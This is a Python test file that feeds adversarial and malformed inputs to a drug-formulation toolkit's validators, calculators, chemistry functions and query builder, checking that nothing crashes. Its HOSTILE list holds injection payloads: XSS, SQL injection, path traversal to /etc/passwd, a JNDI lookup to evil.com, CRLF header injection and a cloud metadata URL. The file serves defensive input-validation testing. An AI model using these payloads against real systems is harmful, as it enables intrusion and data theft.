"""Adversarial and boundary inputs. Nothing here may raise or hang."""
import math
import random

import pytest

from core import calculators, classify, evidence, excipients, resolver, security
from core.predictors import descriptors, solubility
from core.properties import PropertyRecord, PropertySet

HOSTILE = [
    "", " ", "\x00", "\n", "\r\n", "\t", "a" * 10_000,
    "<script>alert(1)</script>", "'; DROP TABLE entries; --",
    "../../../../etc/passwd", "file:///etc/passwd",
    "${jndi:ldap://evil.com/a}", "{{7*7}}", "%00", "%0d%0aSet-Cookie: x=y",
    "\u202eevil", "💊" * 50, "NaN", "Infinity", "-1", "0",
    "http://169.254.169.254/latest/meta-data/",
    "javascript:alert(1)", "data:text/html,<script>alert(1)</script>",
    "aspirin\nX-Injected: true", "aspirin\x1b[31m",
]

NUMERIC = [0, -1, -1e308, 1e308, float("nan"), float("inf"), float("-inf"),
           None, "", "abc", [], {}, True, 1e-300, 0.0]


class TestValidatorsNeverCrash:
    @pytest.mark.parametrize("payload", HOSTILE)
    def test_name_validator(self, payload):
        try:
            result = security.validate_name(payload)
        except security.ValidationError:
            return
        # If it was accepted, it must be inert.
        assert "<" not in result and ">" not in result
        assert "\n" not in result and "\x00" not in result
        assert len(result) <= security.MAX_QUERY_LEN

    @pytest.mark.parametrize("payload", HOSTILE)
    def test_smiles_validator(self, payload):
        try:
            result = security.validate_smiles(payload)
        except security.ValidationError:
            return
        assert len(result) <= security.MAX_SMILES_LEN

    @pytest.mark.parametrize("payload", HOSTILE)
    def test_detect_kind_never_raises(self, payload):
        assert resolver.detect_kind(payload) in ("name", "cas", "smiles", "inchikey")

    @pytest.mark.parametrize("payload", HOSTILE)
    def test_url_builder_refuses_injected_hosts(self, payload):
        with pytest.raises(security.SecurityError):
            security.assert_host_allowed(payload)


class TestCalculatorsNeverCrash:
    @pytest.mark.parametrize("value", NUMERIC)
    def test_dose_number(self, value):
        result = calculators.dose_number(value, value)
        assert result is None or math.isfinite(result)

    @pytest.mark.parametrize("value", NUMERIC)
    def test_carr_index(self, value):
        result = calculators.carr_index(value, value)
        assert result["carr"] is None or math.isfinite(result["carr"])

    @pytest.mark.parametrize("value", NUMERIC)
    def test_ostwald(self, value):
        result = calculators.ostwald_freundlich(value, value)
        assert result is None or math.isfinite(result)

    @pytest.mark.parametrize("value", NUMERIC)
    def test_mad(self, value):
        result = calculators.maximum_absorbable_dose(value, value)
        assert result is None or math.isfinite(result)

    def test_f2_with_junk(self):
        for ref, tst in (([], []), ([None], [None]), (["a"], ["b"]),
                         ([0], [0]), ([float("nan")] * 3, [1, 2, 3]),
                         ([1e308] * 3, [1, 2, 3])):
            result = calculators.f2_similarity(ref, tst)
            assert result["f2"] is None or math.isfinite(result["f2"])

    def test_release_fitting_with_junk(self):
        for times, values in (([], []), ([0, 0, 0, 0], [1, 2, 3, 4]),
                              ([1, 2, 3, 4], [0, 0, 0, 0]),
                              ([1, 2, 3, 4], [100, 100, 100, 100]),
                              (["a"] * 5, [1] * 5),
                              ([1, 2, 3, 4, 5], [-5, -4, -3, -2, -1])):
            fits = calculators.fit_release_models(times, values)
            assert isinstance(fits, list)
            for fit in fits:
                assert math.isfinite(fit.aic) and math.isfinite(fit.r2)

    def test_scale_batch_with_junk(self):
        assert calculators.scale_batch({"a": "x"}, 1, 2) is None
        assert calculators.scale_batch({"a": 1}, 0, 2) is None
        assert calculators.scale_batch({}, 1, 2) == {}

    def test_random_numeric_sweep(self):
        rng = random.Random(1234)
        for _ in range(2000):
            a = rng.choice([rng.uniform(-1e6, 1e6), rng.uniform(0, 1e-9), 0.0])
            b = rng.choice([rng.uniform(-1e6, 1e6), rng.uniform(0, 1e-9), 0.0])
            for fn in (calculators.dose_number,
                       calculators.ostwald_freundlich,
                       calculators.maximum_absorbable_dose,
                       calculators.angle_of_repose):
                out = fn(a, b)
                assert out is None or math.isfinite(out)


class TestChemistryNeverCrashes:
    BAD_SMILES = ["", "not a smiles", "C" * 1000, "[[[[", "C(((", "@@@@",
                  "C1CCCCC", ".", "..", "[Xx]", "C#C#C#C", "\x00C"]

    @pytest.mark.parametrize("smiles", BAD_SMILES)
    def test_descriptors(self, smiles):
        assert isinstance(descriptors.compute(smiles), list)
        assert descriptors.hildebrand(smiles) is None or True
        assert isinstance(descriptors.has_functional_group(smiles, "[NX3]"), bool)

    @pytest.mark.parametrize("smiles", BAD_SMILES)
    def test_solubility_prediction(self, smiles):
        result = solubility.predict(smiles)
        assert result is None or math.isfinite(float(result.value))

    @pytest.mark.parametrize("smiles", BAD_SMILES)
    def test_excipient_screening(self, smiles):
        assert isinstance(excipients.screen_polymers(smiles, 150.0), list)
        assert isinstance(excipients.screen_solvents(smiles), list)
        assert isinstance(excipients.check_compatibility(smiles), list)

    @pytest.mark.parametrize("smiles", BAD_SMILES)
    def test_salt_split(self, smiles):
        parent, counterion = resolver.split_salt(smiles)
        assert isinstance(parent, str) and isinstance(counterion, str)


class TestClassifierNeverCrashes:
    @pytest.mark.parametrize("solubility_value", NUMERIC)
    @pytest.mark.parametrize("dose", [0.001, 1, 10000])
    def test_arbitrary_values(self, solubility_value, dose):
        properties = PropertySet()
        properties.add(PropertyRecord("solubility", solubility_value, "mg/mL",
                                      "test", "experimental"))
        properties.add(PropertyRecord("logp", 2.0, "", "test", "experimental"))
        properties.add(PropertyRecord("tpsa", 60.0, "", "test", "experimental"))
        result = classify.classify(properties, dose_mg=dose)
        assert result.bcs in ("I", "II", "III", "IV", "unknown")
        assert result.dose_number is None or math.isfinite(result.dose_number)

    def test_empty_property_set(self):
        result = classify.classify(PropertySet(), dose_mg=100)
        assert result.bcs == "unknown"
        assert result.caveats


class TestEvidenceQuerySafety:
    @pytest.mark.parametrize("payload", HOSTILE)
    def test_query_builder_strips_operators(self, payload):
        query = evidence.build_query(payload, "HPMCAS", "solid dispersion")
        # No unbalanced quoting and no Lucene operators can survive.
        for character in "()[]{}\\*?~^":
            assert character not in query
        assert query.count('"') % 2 == 0
        assert "\n" not in query and "\x00" not in query
